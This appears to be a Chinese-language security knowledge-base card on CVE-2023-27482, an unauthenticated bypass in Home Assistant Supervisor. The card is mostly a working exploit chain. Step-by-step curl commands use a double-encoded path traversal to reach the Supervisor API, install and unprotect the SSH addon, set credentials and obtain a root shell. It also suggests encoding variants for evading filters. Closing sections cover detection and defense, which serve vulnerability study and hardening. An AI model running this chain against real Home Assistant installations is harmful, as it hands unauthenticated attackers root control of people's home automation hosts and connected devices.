---
id: web-generic-auth-home-assistant-hassio-double-encoded-path-noauth-bypass-rce
title: CVE-2023-27482 Home Assistant Supervisor 未授权访问：双重 URL 编码 .%252e 绕过 NO_AUTH 正则与安全过滤，经 /api/hassio 代理穿越到 Supervisor API 安装配置 SSH addon 获 root
type: scenario
domain: web
path: web/generic/auth
technique: hassio-proxy-double-url-encoded-path-traversal-no-auth-bypass-addon-rce
aliases:
- CVE-2023-27482
- Home Assistant 权限绕过
- hassio 双重编码路径穿越
- NO_AUTH 正则鉴权绕过
- app/.* 免鉴权
- SSH addon RCE
- Home Assistant Supervisor 未授权
tags:
- web
- auth-bypass
- path-traversal
- double-url-encoding
- home-assistant
- supervisor
- addon
- rce
- iot
cve:
- CVE-2023-27482
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: Home Assistant Supervisor < 2023.01.1
verification:
  verified_by: verifier-V715
  verified_at: '2026-11-14T01:32:56+08:00'
  notes: 已对照原文与 6 张截图核对：NO_AUTH 正则 app/.*、_handle 鉴权分支、security_filter.py FILTERS 未覆盖双重编码、受影响版本 Home Assistant Supervisor < 2023.01.1 与 CVE-2023-27482 均与原文一致；双重编码 .%252e→.%2e→.. 的两次解码与 Supervisor 归一化说明成立；SSH addon 安装/security/options/restart 步骤及 root id 输出与原文 PoC 一致。未验证点：未搭建 Home Assistant 环境复现，addon slug/选项字段随商店版本可能变化。
---

## 一句话结论

Home Assistant 的 `/api/hassio/{path:.+}` 代理视图用正则决定是否免鉴权，`NO_AUTH` 中的 `app/.*` 让任意以 `app/` 开头的路径跳过认证；攻击者发送双重 URL 编码的 `app/.%252e/...`，经前端解码一次后变成 `app/.%2e/...` 仍匹配 `app/.*`，而安全过滤器的正则只覆盖明文 `../` 等形态、未覆盖 `%25`/`%2e` 组合，随后代理把路径拼进 Supervisor URL，`%2e` 在 Supervisor 侧被还原为 `.` 并归一化，`app/../supervisor/...` 就穿越到 Supervisor 任意 API；未授权者据此安装、配置并重启 SSH addon，设置账号密码后 SSH 登录拿到 root shell。

## 原理

- **入口视图**：`homeassistant/components/hassio/http.py` 中 `HassIOView` 的 URL 模板是 `/api/hassio/{path:.+}`（`path` 可含 `/`），`requires_auth = False`；`_handle` 里先做 `if _need_auth(hass, path) and not request[KEY_AUTHENTICATED]: return 401`，否则 `_command_proxy(path, request)` 把请求转发到 `http://{self._host}/{path}`。
- **鉴权正则过宽**：`_need_auth` 用 `NO_AUTH` 判断是否免认证，其内容为 `^(?:|app/.*|[store/]*addons/[^/]+/(logo|icon))$`——只要路径以 `app/` 开头就直接返回「不需要认证」。这个 `.*` 允许后续出现 `/`，本身就给路径穿越留了空间。
- **为什么需要双重编码**：请求进入 Core 时 URL 路径会被解码一次，`%252e` → `%2e`。鉴权正则匹配的是解码后的 `app/.%2e/...`，`app/` 前缀仍命中，于是跳过认证；`security_filter.py` 的 `FILTERS` 用 `(\.\./)+`、`[a-zA-Z0-9_]=/([a-zA-Z0-9_./])+` 等正则拦目录穿越，但没有覆盖 `(%25|%252E|%2E){2,}/?+` 这类双重编码组合，所以 `.%2e/` 原样通过。
- **为什么最终变成穿越**：`_command_proxy` 把受污染的 `path` 直接拼进 `http://{host}/{path}` 并携带 Core 与 Supervisor 之间的信任头（`_init_header`，含 Supervisor 令牌）。Supervisor 侧再次解码 `%2e` 为 `.` 并做路径归一化，`app/../supervisor/info` 等价于 `/supervisor/info`，未授权请求就获得了 Supervisor 的完整 API 权限。
- **为什么能到 root**：Supervisor API 允许管理 addon。攻击者从 store 安装社区 SSH addon（slug `a0d7b954_ssh`），把 `protected` 设为 false，写入 `username/password` 等 options 并重启 addon；SSH addon 启动后暴露 22 端口，用刚设置的密码登录即进入 Home Assistant 命令行，示例 `id` 为 `uid=0(root)`——整条链从「无需任何凭据的 HTTP 请求」走到主机 root。
- **原文影响版本标记**：Home Assistant Supervisor < 2023.01.1；源码分析基于 Home Assistant Core 2023.2.0（此时补丁已可见），用于还原漏洞路径。

## 触发条件

- Home Assistant Core 的 8123 等端口可达，`/api/hassio/*` 代理未被额外网关鉴权保护；
- Supervisor 版本处于受影响范围（原文标注 < 2023.01.1），且 Core 能访问 Supervisor；
- 目标允许安装/管理 addon，或所需 addon 已存在；SSH addon 可从 store 安装或已安装；
- 攻击者能发送含双重编码点段的 HTTP 请求（无需 Home Assistant 账号）；
- 22 端口对攻击者可达（或在同网段/可端口转发）。

## 利用步骤

1. **验证未授权访问**：`curl http://127.0.0.1:8123/api/hassio/app/.%252e/supervisor/info`，返回 Supervisor 信息而非 401 即绕过成功。
2. **安装 SSH addon**：`POST /api/hassio/app/.%252e/store/addons/a0d7b954_ssh/install`。
3. **关闭保护模式**：`POST /api/hassio/app/.%252e/addons/a0d7b954_ssh/security`，body `{"protected":"false"}`。
4. **写入 SSH 账号密码**：`POST /api/hassio/app/.%252e/addons/a0d7b954_ssh/options`，body 中设置 `ssh.username`、`ssh.password` 等选项（按 addon 选项 schema）。
5. **重启 addon**：`POST /api/hassio/app/.%252e/addons/a0d7b954_ssh/restart`。
6. **SSH 登录**：`ssh 127.0.0.1 -p22 -lhassio`，输入第 4 步设置的密码，得到 root shell。

## PoC

```bash
# 1) 未授权访问 Supervisor API（双重编码绕过）
curl http://127.0.0.1:8123/api/hassio/app/.%252e/supervisor/info

# 2) 安装 SSH addon
curl -X POST http://127.0.0.1:8123/api/hassio/app/.%252e/store/addons/a0d7b954_ssh/install

# 3) 关闭保护模式
curl -X POST http://127.0.0.1:8123/api/hassio/app/.%252e/addons/a0d7b954_ssh/security \
  -H 'Content-Type: application/json' -d '{"protected":"false"}'

# 4) 设置 SSH 账号密码（其余 options 字段按 addon schema 补全）
curl -X POST http://127.0.0.1:8123/api/hassio/app/.%252e/addons/a0d7b954_ssh/options \
  -H 'Content-Type: application/json' \
  -d '{"options":{"ssh":{"username":"hassio","password":"hunter2"},"zsh":true}}'

# 5) 重启 addon 使配置生效
curl -X POST http://127.0.0.1:8123/api/hassio/app/.%252e/addons/a0d7b954_ssh/restart

# 6) 登录
ssh 127.0.0.1 -p22 -lhassio     # 密码 hunter2；id 显示 uid=0(root)
```

说明：addon slug 与选项字段随目标时间点/商店版本可能变化；若 SSH addon 已安装可跳过安装步骤，其他具备命令执行选项（如 `init_commands`）的 addon 也能作为 RCE 载体。

## 变体与关联

- **变体（addon 已有）**：跳过 install，直接 security/options/restart；或改打其他可执行命令的 addon 配置。
- **变体（其他免鉴权前缀）**：`NO_AUTH` 同时放行 `[store/]*addons/<slug>/(logo|icon)` 与 onboarding 场景的 `supervisor/logs`、`backups/<slug>/.+`；凡是把用户路径拼进内部 API 的视图，都要检查类似前缀匹配是否可被点段穿越。
- **变体（过滤器差异）**：安全过滤器的正则黑名单永远滞后于编码组合，除 `%252e` 外还可尝试大小写、多重编码、`%2f` 等，关键是找到「鉴权看到的字符串」与「最终消费方解码后的字符串」不一致。
- **关联**：[[web-generic-ssrf-hassio-addon-stdin-path-traversal-supervisor]]（CVE-2023-41899，同为 Home Assistant Supervisor/addon 安装配置 RCE 的收尾，但入口是已认证的 `hassio.addon_stdin` 服务路径注入，本卡是未认证的代理路径穿越绕过）、[[web-generic-auth-403-resource-suffix-path-dictionary-bypass]]（403/401 的编码与路径形态绕过技巧库）。

## 检测与防御

- **鉴权设计**：不要用「前缀正则」决定免鉴权；对免鉴权路径做精确匹配（白名单到端点与方法），并在完整解码、归一化后再做鉴权与转发决策。
- **输入处理**：拒绝含编码点段（`%2e`、`%252e`、`.`、`..` 各种大小写/组合）的路径；对代理路径做规范化并与允许列表比对，禁止 `..` 段；安全过滤应对解码后的最终路径做检查，而不是只看原始字符串。
- **架构隔离**：Supervisor API 只允许 Core 访问，不应通过 Core 的 Web 端口暴露；对 `/api/hassio` 代理加二次认证或仅限管理网段。
- **运行时检测**：外网来源对 `/api/hassio/*` 的 200 响应、路径中出现 `%25`/`%2e` 组合；短时间内出现 addon `install`、`security`（protected=false）、`options`、`restart` 的连续调用；新增 SSH addon 或 22 端口对外监听。发现后立即检查 addon 配置、SSH 授权与账号。
